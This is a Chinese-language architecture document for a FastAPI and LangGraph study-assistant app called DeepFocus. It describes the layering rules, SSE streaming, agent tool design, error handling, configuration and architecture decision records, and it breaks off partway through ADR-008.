# DeepFocus · 架构说明 v1

> **给未来的自己看，也给面试官看。**
>
> 每条决策都说清“为什么”，不写“就是这么规定”。
>
> **最近更新：2026-12-05**（MCP 只读工具层 + 动态工具目录/执行；
> 原 2026-11-26 的 Agent 阶段说明保留）。**当前实施状态与已知缺口以 §11.4 为准。**

---

## 1. 一句话架构

> **一个 Python 进程里的分层应用：接口层薄、业务层管事务、Agent 层只管图，长任务用 SSE 边跑边推。**
>
> **2026-11-26 起**：检索不再是"回答前必跑的固定流程"，而是模型自己决定要不要调的工具
> （`RAG_PREPASS=0` 默认，旧链路留作对照组）。这条改动改变了 §4.2 的调用链形状，见 §4.2 / ADR-012。

---

## 2. 目录结构

```
E:\DeepFocus\
├── pyproject.toml / uv.lock          uv 项目（依赖声明 + 锁）
├── .env / .env.example               密钥，.env 不进 git
├── Dockerfile / docker-compose.yml   容器化
├── alembic.ini
├── Makefile                          常用命令（dev / migrate / test）
├── docs\
│   ├── API.md                        ⭐ 接口契约 v3.23
│   ├── ARCH.md                       本文件（ADR 都写在 §9）
│   ├── AGENT.md                      ⭐ Agent 阶段设计 + 施工依据 + 实施缺口（§1~§13）
│   ├── RAG_CHUNKING.md               切分策略：token 基准 / 合并规则 / 超长降级
│   └── RAG_EVAL.md                   评测方法论（为什么"找到"≠"够用"）
├── eval\                             ⭐ 评测产物（数据集 / 基线 / 结果）
│   ├── rag\                          73 条标注集 + baseline.json + runs/reports
│   └── agent\                       40 回归 + 18 能力 + 2 故障（脚本 eval/agent/）
├── scripts\                          ⭐ 离线脚本（不走 HTTP，不进服务进程）
│   ├── _common.py                    脚本共用工具（语料目录解析）
│   ├── metrics.py / set_password.py  运维指标 / 改密码（交互式不回显）
│   ├── precheck\                     loader / 多格式 / splitter / embedding / tokenizer / ⭐ check_graph_shape
│   ├── ingest\                       ingest_notes.py / backfill_documents.py
│   └── eval\                         check_retrieval.py / run_all.py / ragas_eval.py / audit_answers.py / in_domain_judge.py
├── src\deepfocus\                    ⭐ src-layout
│   ├── main.py                       FastAPI 入口
│   │   （worker.py 未建：后台任务入口，等上传转异步时再加）
│   ├── core\
│   │   ├── config.py                 配置（pydantic-settings，启动即校验）
│   │   ├── crypto.py                 ⭐ Fernet 密文（BYOK 的 Key，密钥由 JWT_SECRET 派生）
│   │   ├── security.py               密码哈希（scrypt）+ JWT 签发/验签
│   │   ├── contracts.py              跨层共享的枚举/常量（避免 services↔schemas 反向依赖）
│   │   ├── logging.py                结构化日志 + request_id 注入
│   │   ├── exceptions.py             DomainError 家族
│   │   └── middleware.py             Request-ID / 异常映射 / CORS
│   ├── api\
│   │   ├── router.py                 汇总子路由挂到 /api/v1
│   │   └── v1\
│   │       ├── health.py             /health 探活
│   │       ├── auth.py               登录 / 注册（JWT）
│   │       ├── checkins.py           打卡 + 热力图
│   │       ├── spaces.py             空间 CRUD + 科目 + 对话列表 + 空间内资料/笔记
│   │       ├── conversations.py      消息存取 + 聊天 SSE + ⭐ 确认卡（pending / resume）
│   │       ├── documents.py          资料详情 / 删除 / ⭐ 改正文（PATCH 后重新切分向量化）
│   │       ├── plans.py              计划 CRUD（用户直接读写，不经过模型）
│   │       ├── memories.py           记忆页（改 / 删）
│   │       ├── questions.py          ⭐ 题库：AI 出题 / 作答判分 / 错题本 / 待复习
│   │       ├── settings.py           账号 / BYOK / 可用模型
│   │       └── admin.py              运维指标
│   ├── schemas\                      API 契约模型（Pydantic，⭐ 路由文件里不许再写 class）
│   │   ├── checkin.py / space.py / conversation.py / document.py
│   │   ├── plan.py / subject.py / memory.py / question.py（题库 HTTP 契约）
│   │   ├── quiz_generation.py        QuizItem / QuizDraft（AI 结构化输出，内部契约）
│   │   ├── setting.py                LlmSettingOut / AvailableModelsOut
│   │   └── user.py
│   ├── services\                     ⭐ 业务编排 + 事务边界
│   │   ├── checkin_service.py / space_service.py / subject_service.py
│   │   ├── conversation_service.py   对话 + 消息 + ⭐ 图的两条入口（chat_stream / resume_stream）
│   │   ├── plan_service.py           计划 CRUD（和工具层共用 repositories/plan_repo.py）
│   │   ├── document_service.py       上传：校验 → 临时文件 → 解析 → ingest_text
│   │   ├── user_service.py / user_setting_service.py    鉴权 / BYOK 与模型配置
│   │   ├── metrics_service.py        运维指标聚合
│   │   ├── question_service.py       ⭐ 题库：从科目笔记出题（结构化输出）/ 判分 / 间隔复习 / 错题本
│   │   ├── agent\                    ⭐ 工具的**实现**（agent/ 只放 schema 合同）
│   │   │   ├── tool_trace.py         每次工具调用写一条 df_trace(kind='tool')
│   │   │   └── toolbox\              base（session 工厂 / cite 分配 / 留痕）+ notes / study / plan / memory
│   │   ├── memory\                   ⭐ 独立记忆层（M1）
│   │   │   ├── schema.py             三层作用域：global / space / session
│   │   │   ├── write.py              写入 + 去重合并
│   │   │   ├── inject.py             编成 memory_block 注入 system prompt
│   │   │   └── manage.py             记忆页的读 / 改 / 删
│   │   └── rag\                      ⭐ RAG：入库四段 + 检索三段，每段都是原子函数
│   │       ├── __init__.py           包级出口（也是唯一入口）
│   │       ├── formats.py            后缀常量（md / office / slide）
│   │       ├── loader.py             ① 文件 → markdown 文本（markitdown）
│   │       ├── splitter.py           ② 按标题切，token 基准
│   │       ├── embedding.py          ③ 批量向量化（10 条/批，并发 5，重试 3）
│   │       ├── store.py              ④ 写 df_document_chunk + df_document（同事务）
│   │       ├── pipeline.py           编排：ingest_text / NotesIngestor
│   │       ├── rewrite.py            查询改写（旧路径 & 检索工具共用）
│   │       ├── retrieval.py          召回 + 阈值 + 按节回填（space_id 过滤）
│   │       └── rerank.py             qwen3.7-text-rerank 精排
│   ├── repositories\                 数据访问（单表 CRUD，不 commit）
│   │   ├── checkin_repo.py / space_repo.py / subject_repo.py
│   │   ├── conversation_repo.py      含 get_with_owner：JOIN space 校验归属
│   │   ├── message_repo.py / plan_repo.py / memory_repo.py
│   │   ├── user_repo.py / user_setting_repo.py
│   │   ├── trace_repo.py             把 kind='rag' / kind='tool' 聚合成运维指标
│   │   ├── question_repo.py          ⭐ df_question（列表/标签聚合/批量建题）
│   │   ├── mistake_repo.py           ⭐ df_mistake（原子 upsert / 间隔复习 / 错题查询）
│   │   ├── attempt_repo.py           ⭐ df_question_attempt（每次作答的判分结果）
│   │   ├── document_repo.py          ⭐ df_document（含 upsert：ON CONFLICT DO UPDATE）
│   │   └── document_chunk_repo.py    ⭐ df_document_chunk
│   ├── models\                       ORM（14 张业务表，全部 df_ 前缀）
│   │   ├── base.py                   ⭐ DeclarativeBase + 约束命名约定
│   │   ├── user.py / user_setting.py 账号 / BYOK 与模型设置
│   │   ├── space.py / subject.py     空间 / 科目（⭐ 科目是主组织维度：对话/资料/计划/打卡都带 subject_id）
│   │   ├── conversation.py / message.py / study_record.py / plan.py
│   │   ├── memory.py                 ⭐ df_memory（三层作用域）
│   │   ├── question.py               ⭐ df_question / df_mistake / df_question_attempt
│   │   ├── trace.py                  df_trace（rag / tool / chat 三类；conversation_id 供评测关联）
│   │   ├── document.py               ⭐ df_document（文档表，含 raw_text）
│   │   └── document_chunk.py         ⭐ df_document_chunk（vector 1024）
│   ├── agent\                        ⭐ 图，不懂 HTTP / DB
│   │   ├── state.py                  ChatState（messages + mode/retrieved/tool_rounds/cited_chunks/revision_round/remaining_steps）
│   │   ├── nodes\                    ⭐ 一个节点一个文件（2026-11-27 从单文件拆开）
│   │   │   ├── dispatch.py           入口：校验 context / 清零本轮计数
│   │   │   ├── chat_model.py         决策：结构化一步（thought + 动作/收工）
│   │   │   ├── write_answer.py       收工写作：按要点写正文（真流式）
│   │   │   ├── after_tools.py        记账：收引用 / 判预算（不判断答案好坏）
│   │   │   ├── fallback.py           兜底话术
│   │   │   ├── system.py             提示词组装（今天 / 记忆 / 工具清单）
│   │   │   └── common.py             共用常量与小工具
│   │   ├── prompts\                  ⭐ 纯文本资产（按用途分文件，不含逻辑）
│   │   │   ├── chat.py               SYSTEM / RAG / NO_RAG / AGENT_PROMPT
│   │   │   ├── react.py              REACT_SYSTEM_PROMPT
│   │   │   ├── final.py              FINAL_SYSTEM
│   │   │   ├── quiz.py               ⭐ QUIZ_SYSTEM / QUIZ_USER（AI 出题）
│   │   │   └── retrieval.py          REWRITE / RERANK
│   │   ├── subgraphs\                ⭐ 独立子图（不注册进 chat graph）
│   │   │   └── quiz\
│   │   │       ├── state.py          QuizGenState / QuizContext
│   │   │       ├── graph.py          START → plan → Send → generate_type → validate → END
│   │   │       ├── judge.py          简答/计算 rubric 阅卷（agent 层，不碰 DB）
│   │   │       ├── sympy_check.py    计算题最终答案的符号/数值等价校验
│   │   │       └── nodes\            plan / generate_type / validate
│   │   ├── llm.py                    build_chat_model 工厂（BYOK：用户 Key 优先）
│   │   ├── node_policies.py          节点级重试/缓存策略（LLM 重试；纯节点缓存）
│   │   ├── context.py                AgentContext（toolbox / llm / memory_block / tool_mode）
│   │   ├── graph.py                  ⭐ 编译：7 节点、只有 2 条静态边，其余全走 Command
│   │   ├── middleware.py             评测用工具故障注入（生产默认 no-op）
│   │   ├── runtime.py                checkpointer 生命周期 + graph_for(tools) 缓存
│   │   └── tools\                    ⭐ 15 个本地工具 schema（本包不许 import sqlalchemy）
│   │       ├── notes.py              search_notes / fetch_chunk_context
│   │       ├── study.py              get_study_stats / list_spaces
│   │       ├── plan.py               save_plan / list_plans / delete_plan（改删都 interrupt）
│   │       └── memory.py             remember_space / remember_global / recall_memory
│   ├── mcp\                          ⭐ MCP 只读工具服务（独立进程）
│   │   ├── server.py                 FastMCP /mcp + 5 个只读工具
│   │   ├── auth.py                   MCP JWT audience/scope 中间件
│   │   ├── context.py                从 token 取 user/space
│   │   └── tools.py                  ToolBox 只读封装
│   └── deps.py                       FastAPI Depends 集合
├── migrations\                       Alembic 版本（当前单头 d1e2f3a4b5c6）
├── tests\
│   ├── unit\                         12 个文件 / 79 条：图层 + 工具层 + 评测判分
│   ├── integration\                  跑真 PG 的 repo / service（⚠️ 尚空）
│   └── conftest.py
└── web\                              ⭐ 前端 Vue3 + Vite
    └── src\
        ├── api\                      http.js（统一错误格式 + FormData）/ index.js（SSE）
        ├── lib\                      ⭐ markdown.js（marked → DOMPurify 清洗）
        ├── views\                    Today / Chat / Plan / Stats / Bank / Docs / Memory / Ops / Settings / Profile / Login
        ├── components\               Icon / Modal / SideNav / DocReader（资料阅读视图）
        └── styles\                   app.css（主题化）/ markdown.css（正文排版）
```

---

## 3. 五层职责与依赖方向

**⭐ 依赖**只能向下**，不能向上、不能横穿：**

```
        api  (接口层)
         ↓
      services  (业务编排)
       ↓      ↘
repositories   agent   (图)
       ↓
     models
```

| 层 | 只做 | 绝不做 |
|---|---|---|
| **api** | **HTTP 语义：解析入参、调 service、拼响应、SSE 推流** | ❌ 不写 SQL、不 import `langgraph`、不 `commit` |
| **services** | ⭐ **编排多个 repo + 调 agent + 事务边界** | ❌ 不碰 `Request`、不拼 JSON |
| **repositories** | **单表查询/写入，返回领域对象** | ❌ 不 `commit`、不做业务判断 |
| **models** | **表结构映射** | ❌ 不出现在 `api` 的返回里 |
| ⭐ **agent** | **图的构建与执行；`agent/tools/` 只放工具 schema 合同** | ❌ 不 import `fastapi`、不碰 DB session、**不 import `sqlalchemy`** |

**⭐⭐ 核心规矩：**`agent/` 必须能脱离 FastAPI 单独跑** —— 这样它可单测、可搬到 `worker.py`、可换框架。**

### 3.1 ⭐ 工具为什么"两层"（2026-11-26 补充）

工具全都要查库，但 `agent/` 又不许碰 DB。解法是把**合同**和**实现**拆开：

| 位置 | 放什么 | 约束 |
|---|---|---|
| `agent/tools/*.py` | `@tool` 函数：参数 schema + docstring（**这是模型看到的菜单**）+ 一行转发 | 不许 import `sqlalchemy`；`user_id`/`thread_id` 绝不进签名 |
| `services/agent/toolbox/*.py` | 真正的实现：开 session、调 repo/service、写 `df_trace` | 由 `AgentContext.toolbox` 注入到 `runtime.context` |

- 身份从 `runtime.context` 取，**模型伪造不了**（对照 11-24 删掉的 `X-User-Id` 后门）。
- 工具箱改成**每次工具调用自开一个 session**（持 `session_factory`）：`ToolNode` 用 `asyncio.gather` 并发跑同批工具，共用请求级 `AsyncSession` 会报 `concurrent operations are not permitted`（真机 2/3 工具 degraded）。
- 引用编号 `cite` 也由工具箱按轮分配（`asyncio.Lock` 防并发抢号），**不靠模型自己数**。

---

## 4. 调用链（含 SSE）

### 4.1 普通接口（`POST /checkins`）

```
HTTP → middleware(分配 request_id)
     → api/v1/checkins.py       校验 schema
     → services/checkin_service 开事务
         → repositories/checkin_repo   INSERT
         → commit
     → 返回 201
```

### 4.2 ⭐ SSE 接口（`POST /conversations/{id}/messages`）

> ⚠️ **2026-11-26 更正**：本节原来写的是 `POST /plans/generate`，**那个接口没有实现**（计划生成改道到聊天内确认卡，见 §4.3）。

```
HTTP → middleware(分配 request_id)
     → api/v1/conversations.py     返回 StreamingResponse
         ↓
     services/conversation_service.chat_stream(conversation_id, user_id, content)
         ↓ 取 space_id / 记忆块 / 用户 BYOK 模型 → 组装 AgentContext
         ↓
         runtime.graph.astream(inputs, config, context=ctx,
                               stream_mode=["messages","custom","updates"])
             ↓  models  → token 增量
             ↓  custom  → sources（工具箱在 after_tools 里通过 stream_writer 推）
             ↓  updates → __interrupt__（工具层 interrupt 冒上来的）
         ↓ 逐事件翻成 SSE（title / thought / sources / delta / stage / pending_approval / end）
         ↓
     SSE 推给前端 → 最后推 end
```

**⭐⭐ 关键：前端不知道 LangGraph 的存在。**`conversation_service._stream_graph()` 是 chat 与 resume **共用的唯一翻译层**，
`__interrupt__` → `pending_approval`，`custom{"type":"sources"}` → `sources`，AIMessageChunk 的正文 → `delta`。
> ⚠️ 2026-11-27：`reasoning` 这一路已删（生成模型不再产出 `reasoning_content`，见 ADR-014 第 3 条）。

**⭐ 两条流式通道的契约完全一样**：前端 `send` 和 `resume` 走同一个事件处理入口（`ChatView` 里唯一的"事件 → 消息对象"函数），
所以"确认后继续"和"正常提问"在 UI 上不会有第二种渲染路径。

### 4.3 ⭐ 中断怎么落到 HTTP 上（工具层中断 + 确认卡）

> ⚠️ **2026-11-26 重写**。旧版写的是 `POST /plans/confirm {thread_id, action, feedback}` 三态，**未实现**。
> 现在确认点落在**工具层**（`save_plan` / `delete_plan` 各自 `interrupt`）。原来的 `approval` 节点已 **2026-11-27 删除**（无入边、运行时不可达）。

```
POST /conversations/{id}/messages
   模型决定调 save_plan
   → 工具内部 interrupt(...) → 图停在 checkpoint（thread_id = df_conversation.thread_id，UUID）
   → _stream_graph 收到 __interrupt__ → SSE {"type":"pending_approval", ...}
   → 流结束；前端渲染确认卡

POST /conversations/{id}/resume  {decision: "approve"|"reject", message?}
   → Command(resume=payload) 重新进图（⚠️ 必须重新传 context，中断不保存上下文）
   → approve：落库 → 模型继续 → 正文流
   → reject ：返回 denied + USER_CANCELLED，理由进 error.message → 模型据此重排
```

- ⭐ **刷新页面要能"重新看见"确认卡**：`GET /conversations/{id}/pending` 从 checkpoint 里把挂起的中断捞回来
  （中断时没有正文产出，消息列表里根本没有它）。
- ⭐ **新消息进来先收尾**：`_settle_pending()` 用 `reject` 把悬挂的中断结掉，
  否则历史里留下孤立 `tool_calls` → 下一次模型调用直接 400。
- **`thread_id` 语义（ADR-007，2026-12-01 修正）**：一个 conversation 对应一个 thread，但 thread_id 是 `df_conversation.thread_id`（UUID hex），**不再等于** `str(conversation_id)`；自增 id 可能被序列回退复用，直接用会串会话。
- ⚠️ **一处已知缺口**（详见 §11.4）：
  1. `resume` **只有 approve / reject，没有 `edit`** —— 用户不能"改两个参数再放行"，只能 reject 让模型重排。
- ✅ **2026-11-27 已清理**：`state.mode` 恒为 `"chat"` 的假分支、`plan_model`、`approval` 三个死节点/死字段全部删除。
  "计划"不再是"模式"，而是模型调 `save_plan` 工具（工具自带校验 + 确认卡）。图现在 = 真实可能走到的路径。
- ⚠️ **禁止**：Plan 做成第二张图却共用 conversation 的 thread_id —— 两张 state 结构不同的图写同一 thread，channel 互相覆盖，状态错乱。

---

## 5. 资源生命周期（`lifespan`）

**⭐ 这些东西**启动时建一次，全局复用**，不是每请求建：**

```python
@asynccontextmanager
async def lifespan(app):
    settings = load_settings()                 # ① 配置（缺字段直接崩）
    await init_db(settings.database_url)        # ② 连接池
    app.state.graph, app.state.store = await build_graph(settings)   # ③ ⭐ 图只编译一次
    yield
    await close_db()                            # ④ 释放
```

**⚠️ 反例：在路由函数里 `builder.compile()` —— 每次请求编译一次，慢几百毫秒，还泄漏连接。**

**⭐ `build_graph()` 放在 `agent/runtime.py`，返回 `(graph, store)`，`app.state` 挂上，`deps.py` 里用 `Depends` 取。**

---

## 6. 异常映射（路由里不写 try/except）

```python
# core/exceptions.py
class DomainError(Exception):
    code = "INTERNAL"; http_status = 500
    def __init__(self, message: str): self.message = message

class DocumentNotFound(DomainError):
    code = "DOCUMENT_NOT_FOUND"; http_status = 404

class UpstreamError(DomainError):
    code = "UPSTREAM_ERROR"; http_status = 502   # 502 明确"锅在依赖方"
```

```python
# core/middleware.py 统一拦
@app.exception_handler(DomainError)
async def handle(request, exc):
    return JSONResponse(
        status_code=exc.http_status,
        content={"error": {"code": exc.code, "message": exc.message,
                           "request_id": request.state.request_id}},
    )
```

**⭐⭐ 业务层只管 `raise DocumentNotFound("...")`，不用关心 HTTP 状态码。**

**注册是统一的，只有一处**：`core/middleware.py::register_exception_handlers()`。
新增一个异常类**不需要**改路由、也不需要再写 handler —— 只要继承 `DomainError`，就被 ① 号处理器接住。

```python
# core/middleware.py —— 四个处理器，一次注册，全局生效
app.add_exception_handler(DomainError, domain_error_handler)               # ① 业务异常
app.add_exception_handler(RequestValidationError, validation_error_handler) # ② 参数 422
app.add_exception_handler(IntegrityError, integrity_error_handler)          # ③ 约束 409
app.add_exception_handler(Exception, general_exception_handler)             # ④ 兜底 500
```

统一响应体（前端只认这一个结构，不用按接口猜）：

```json
{"error": {"code": "DOCUMENT_NOT_FOUND", "message": "文档不存在", "request_id": "req_1a2b3c4d"}}
```

⚠️ **新增异常只做两件事**：定 `code`（大写蛇形，前端用它判断）+ 定 `http_status`。
不要在类里加逻辑，也不要在路由里 `try/except` —— 一旦破例，错误响应格式就开始分叉。

**⚠️ SSE 接口例外**：流已经开始推了就不能改状态码，所以要在**推第一帧之前**把能失败的事做完（校验 token、查 thread_id），中途失败只能推 `error` 事件。**鉴权必须发生在建流之前。**

### 6.1 鉴权相关的异常（401 / 403）

鉴权阶段新增的异常，同样只继承 `DomainError`、只定 `code` + `http_status`：

| 异常类 | `code` | status | 什么时候抛 | 前端该干什么 |
| --- | --- | --- | --- | --- |
| `Unauthorized` | `UNAUTHORIZED` | 401 | 没带 `Authorization` 头 / 验签失败 / token 已过期 | 跳登录页 |
| `InvalidCredentials` | `INVALID_CREDENTIALS` | 401 | 登录时：用户名不存在 / 密码错 / 账号被停用 | 原地提示"用户名或密码错误" |
| `Forbidden` | `FORBIDDEN` | 403 | 身份有效但操作被禁（**当前用于"注册开关关闭"**：`ALLOW_SIGNUP=false`） | 提示"注册已关闭" |
| `UsernameExists` | `USERNAME_EXISTS` | 409 | 注册时用户名已被占用（业务层主动查重） | 提示"用户名已存在" |

⚠️ **注册有两个 409 但来源不同**：`USERNAME_EXISTS` 是主动查重，`CONFLICT` 是两个同名请求
同时通过查重后撞唯一约束的兜底。对前端是同一件事，统一按"用户名已存在"处理。

**⚠️ 为什么 401 要拆成两个类**：HTTP 状态码一样，前端行为完全不同 ——
token 过期要**跳登录页**，登录密码敲错只需**原地红字提示**。
用 `code` 区分；不要靠 `message` 文案去猜，文案随时会改。

**⚠️ `InvalidCredentials` 的文案与耗时必须统一**：对"用户名不存在"和"密码错误"用**同一句** message，
且两种情况都要跑一次假哈希（见 §12.3），否则攻击者能靠文案或响应时间反推账号是否存在。

**⚠️ 403 还是 404**：查别人空间里的资源时，当前实现是 `where user_id = :u`，
天然查不到 → 返回 404。**这是有意为之**：返回 403 等于告诉对方"这个 id 真实存在，只是不属于你"。
`Forbidden` 只留给"身份合法但操作本身被禁"的场景（如账号被停用后仍持有效 token 做写操作）。

**⚠️ 依赖注入里也能抛**：`get_current_user_id` 作为 FastAPI 依赖直接 `raise Unauthorized(...)`，
异常同样会被 ① 号处理器接住，路由函数里一句 `try` 都不用写。
**不要**改成"返回 None 让路由自己判断"——那会把 401 的判断逻辑散到每个接口里。

**⚠️ `WWW-Authenticate` 头（暂缓，记录在案）**：RFC 7235 要求 401 响应带 `WWW-Authenticate: Bearer`。
当前 `_error_response()` 不支持附加响应头；浏览器 `fetch` 不校验这个头，前端完全无感。
**建议暂不做**；若要做，给 `DomainError` 加一个可选 `headers: dict` 属性，在 `domain_error_handler` 里透传给 `JSONResponse`。

---

## 7. 配置（启动即失败，而不是跑一半才崩）

```python
# core/config.py
class Settings(BaseSettings):
    model_config = SettingsConfigDict(env_file=".env", extra="ignore")

    env: Literal["dev", "prod"] = "dev"
    database_url: PostgresDsn
    llm_api_key: SecretStr
    llm_base_url: str
    llm_model: str = "deepseek-v4.1-flash"
    log_level: str = "INFO"
```

**⭐ 好处：少配一个环境变量，**服务启动就报错**，而不是跑到一半 `KeyError`。**

### 7.1 ⚠️ `.env` 与 `os.getenv` 的坑（2026-11-23 修）

pydantic 的 `env_file` **只把 `.env` 读进 `Settings` / `RagSettings` 自己的字段，不写 `os.environ`**。
而 `services/rag/retrieval.py` 是直接 `os.getenv` 取值的（`RAG_TOP_K`、`RAG_SECTION_EXPAND*`）。

**所以 2026-11-23 之前，写进 `.env` 的所有 `RAG_*` 参数全部不生效，只有命令行传才行。**
修复：`core/config.py` 里显式 `load_dotenv(BASE_DIR / ".env", override=False)`。
`override=False` 保证命令行/父进程优先，`.env` 不会静默盖掉外部配置。

### 7.2 检索相关参数（都是 `os.getenv` 直读，改了要重启）

| 变量 | 默认 | 含义 |
|---|---:|---|
| `RAG_TOP_K` | 6 | 召回条数。4→6 的 A/B 见 §11 |
| `RAG_SECTION_EXPAND` | **1** | 按节回填开关。`0` = 纯 top-6（一键回滚，代码全留） |
| `RAG_SECTION_EXPAND_HITS` | 1 | 从 top-N 逐条回填。**top2 与 top1 逐条指标完全一致，多花 0.88 条**，所以是 1 |
| `RAG_SECTION_EXPAND_TOTAL` | 4 | 回填总条数上限 |
| `RAG_SECTION_EXPAND_PER_HIT` | 3 | 单条命中最多回填几个 |
| `RAG_SECTION_EXPAND_WINDOW` | **2** | `chunk_index ± window` 兜底半径。**2 是纯收益**：连贯性 51.8%→58.7%，AllHit 不变，字符 +12.5%。3 才多救 1 条但多花 7% 字符（2026-11-23 从 1 调到 2） |
| ⭐ `RAG_PREPASS` | **0** | **链路开关**：`0` = agent 自主调工具（默认，ADR-012）；`1` = 旧"回答前必查"管线，留作对照组。切它等于换链路，**指标不可比** |

> 判分模型相关见 §11 生成层：`JUDGE_MODEL`（默认回退 `LLM_MODEL`）、`JUDGE_TEMPERATURE`。

---

## 8. 测试策略（2026-11-26 补充现状）

| 层 | 测什么 | 要不要 DB | 现状 |
|---|---|---|---|
| ⭐ **unit** | **schema 校验、agent 节点函数（mock 模型）、工具层、SSE 事件构造** | ❌ 不要 | ✅ **12 个文件 / 79 条**（`tests/unit/`） |
| **integration** | **repo 的 SQL、service 的事务** | ✅ 要（测试库） | ⬜ **一条没有** |
| **e2e** | **整条 HTTP** | ✅ 要 | ⬜ 没有（靠 `scripts/eval/audit_answers.py` 打真服务代替） |

**⭐ 现状**：业务/接口层测试是空的，79 条里绝大部分是评测判分逻辑与 agent 图层/工具层。
补 integration 的前提是测试库（`deepfocus-pg` 之外再起一个），这条一直押后。

**⭐ 另外两条门禁（手动，不自动）**：
- `scripts/precheck/check_graph_shape.py` —— 图形状 16 条 langgraph 语义断言（**升级 langgraph 前先跑**）
- `scripts/eval/run_all.py` —— 检索回归门禁（对比 `eval/rag/baseline.json`，跌幅 >2 点 exit 1）
- ⚠️ 两者都**没有进 CI、没有 pre-commit**：红了只在你记得跑的时候才知道。

---

## 9. ADR（架构决策记录）

### ADR-001 用 uv 而不是 conda

- **背景**：需要环境隔离 + 依赖管理
- **选择**：uv（`pyproject.toml` + `uv.lock`）
- **理由**：快 10 倍、`pyproject.toml` 是 PEP 621 标准、不再依赖 conda 生态
- **代价**：需要理解“声明式依赖 + lock”这套（比 `pip install` 多一层概念）

### ADR-002 不拆 API / Agent 服务，但代码分两个入口

- **背景**：Agent 跑 10~30 秒，理论上该异步化
- **选择**：同进程 + **SSE 流式**；`main.py` 和 `worker.py` 共用 `services/` 与 `agent/`
- **理由**：单用户阶段拆服务是纯负担（队列、worker、任务状态机）
- **以后怎么拆**：把 `worker.py` 单独打包，`services/` `agent/` 一行不改

### ADR-003 计划生成改 SSE 而不是轮询

- **背景**：LLM 调用 10~30 秒，普通 JSON 会让用户干等
- **选择**：SSE（`text/event-stream`），推 `stage` / `pending_approval` / `approved`
- **理由**：HTTP 单向推送足够，比 WebSocket 轻；浏览器原生支持
- **代价**：前端要读流；中间件/代理要关缓冲

### ADR-004 全部用同一个 PG 库，业务表加 `df_` 前缀

- **背景**：`PostgresSaver` / `PostgresStore` 要 PG；业务数据也要 PG
- **选择**：一个库，业务表 `df_` 前缀
- **理由**：一个连接串、一个备份、事务可以跨（未来可能有用）
- **代价**：职责没物理隔离，靠命名约定

### ADR-005 数据库迁移用 Alembic

- **背景**：会反复改表，且部署环境已有数据
- **选择**：Alembic（`alembic revision --autogenerate`）
- **理由**：改表不怕丢数据；迁移脚本进 git，可回溯
- **代价**：每次改 model 要生成 + review 迁移脚本

### ADR-006 RAG 向量存储用 pgvector，不引 Milvus

- **背景**：RAG 需要向量存储；学习期用过 Milvus（`E://milvus`）
- **选择**：pgvector 扩展（PG 容器本身就是 pgvector 版），新表 `df_document_chunk`
- **理由**：一个库搞定业务数据+向量，不加运维组件；embedding 与 LLM 同供应商（DashScope）
- **代价**：超大规模检索有性能上限；向量列维度与模型绑定（换 embedding 模型 = 全量重算）

### ADR-007 执行态与投影双轨——checkpointer 是 AI 真相，`df_message` 是展示投影

> 2026-11-14 审查 → 2026-11-15 修订。第一版曾主张"chat 去 checkpointer、`df_message` 唯一真相"，**已否决**：与 agent-service-toolkit（4.5k★）、mirobody（生产）等社区实践相反，且未来上工具/推理后，纯文本重放会丢失 tool_calls 与 reasoning（mirobody 删除 424 行重放代码的原始教训）。

- **背景**：AI 回复曾同时存在于三处——checkpointer、生成器内的 `full` 字符串、`df_message`。`chat_stream` 只把当前一句放进 state，**历史实际由 checkpoint 按会话的 `thread_id`（UUID）恢复**。三个故障：断开丢投影（`finally` 外才写）、删除会话留孤儿 thread、投影与 AI 记忆缺乏明确边界。
- **决策**：
  1. **双轨分工，写成不可违的三层铁律**（这是本 ADR 的核心，任何后续改动不得违反）：
     - **AI 上下文 → 只从 checkpoint 恢复**（`chat_stream` 只传当前一句）
     - **前端展示 → 只读 `df_message` 投影**
     - **`aget_state` → 只服务图执行与调试，永不进入 API 层**
  2. **断开容忍**：投影缺一句就是缺，前端把它渲染为「生成时连接中断」，**禁止回 checkpoint 补写**（补写即双写，双真相换个地方复活）。写入用 `asyncio.shield()` 保护，详见「代价」。
  3. **投影的消息形态**：`df_message` 增 `kind` 字段（可空，`chat` / `tool`），本期只写 `chat`；RAG 上线后按需写入 `tool` 摘要。投影**只记可读文本，不记原始 tool_calls JSON**（原始结构归 checkpoint）。
  4. **thread 语义统一**：**一个 conversation = 一个 thread**（`thread_id = df_conversation.thread_id`，UUID hex；**不再**等于 `str(conversation_id)`，2026-12-01 修正）。**Plan 是 mode 不是 thread**——实现形态必须是**一张 StateGraph + state 内 `mode` 字段 + 条件路由**（chat 链 / plan 链）。
     - ⚠️ **反例（禁止）**：Plan 做成第二张图却共用 conversation 的 `thread_id`——两张 state 结构不同的图往同一个 thread 写 checkpoint，channel 互相覆盖，状态直接错乱。
- **理由**：
  - 与社区主流一致：agent-service-toolkit 无消息表、历史全走 checkpoint；mirobody 明确注释「checkpointer for execution state, own table for the readable transcript 是标准生产形态」
  - 投影表不是"第二真相"，而是**降级的可查询副本**：搜索、统计、分页只能靠它（checkpoint 是 blob，不能 SQL 查询）
  - 保留 checkpointer = interrupt / 工具调用零重构；去掉 checkpointer 唯一省的是启动开销，代价是未来两次重构
- **代价 / 实现约束**：
  - **`finally` 里写库必须 `asyncio.shield()`**：客户端断开时 `CancelledError` 会传进 `finally`，其中新起的 `await`（新 session 写库）**可能被二次取消**，投影照样缺。`shield` = 给协程套保护罩：取消信号打在外层、内层继续执行到完成；外层 `await shield()` 处仍会收到 `CancelledError`，须吞掉且不依赖返回值。
  - 即便 shield，进程被强杀仍可能丢最后一句 —— **投影完整性是"尽力而为"**，在 ADR 里明确容忍，不引入补偿逻辑。
  - 删除会话时 `adelete_thread(conversation.thread_id)`（UUID；清理失败重试 3 次，还不成就记 error 日志，用 `scripts/gc_checkpoints.py` 回收孤儿）；checkpointer 为 None 或表不存在时视为已删（容错照 game-designer）。
  - 投影与 AI 记忆存在瞬时差（断开那一句）：**接受，不补偿**。
- **状态**：✅ 已决策（2026-11-15）。实施项：①`conversations.py` 的 `save_assistant_message` 进 `finally` + `asyncio.shield`；②`delete_conversation` 增 `adelete_thread`；③`df_message` 加 `kind` 列；④ARCH §4.3 thread 语义改为"一个对话一个 thread、Plan 是 mode"。

---

### ADR-008 单独建 `df_document` 表，不从 chunk 表反推文档列表

> 2026-11-17。起因：RAG 入库跑通后要接资料库页面，一开始的方案是 `SELECT source_name, count(*) ... GROUP BY source_name`，被否。

- **背景**：`df_document_chunk` 一行 = 一个分块，库里 1428 行。资料库页面要展示的是"81 份文档"，两者的粒度不同。最省事的做法是每次 `GROUP BY source_name` 现算，但有三个绕不过去的问题。
